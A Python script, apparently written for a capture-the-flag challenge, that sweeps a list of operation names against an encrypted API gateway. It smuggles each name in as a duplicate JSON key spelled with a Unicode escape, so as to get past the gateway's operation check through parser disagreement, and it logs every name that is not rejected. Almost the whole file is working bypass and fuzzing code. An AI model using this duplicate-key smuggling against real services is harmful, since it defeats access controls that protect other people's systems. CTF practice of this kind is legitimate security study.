#!/usr/bin/env python3
"""Escaped-key duplicate-op bypass oracle sweep over bypass_names.json."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def call_raw(g, pt_bytes):
    g.seq += 1
    seq = g.seq
    iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:200]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    pt2 = g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"]))
    return st, pt2.decode()

def main():
    names = json.load(open('/home/thinh/ctf/bypassctf/scratch/73/bypass_names.json'))
    print("names:", len(names), flush=True)
    g = gw.Gateway(); g.boot()
    hits = 0
    for i, name in enumerate(names):
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":{}}').encode()
        try:
            st, body = call_raw(g, pt)
        except Exception as e:
            print("EXC", name, str(e)[:80], flush=True); time.sleep(3); continue
        if st == 400 and "bad envelope" in body:
            pass
        else:
            hits += 1
            print("HIT", name, "->", st, body[:300], flush=True)
        time.sleep(0.7)
        if (i + 1) % 50 == 0:
            print("progress", i + 1, "hits", hits, flush=True)
    print("done hits", hits, flush=True)

if __name__ == '__main__':
    main()
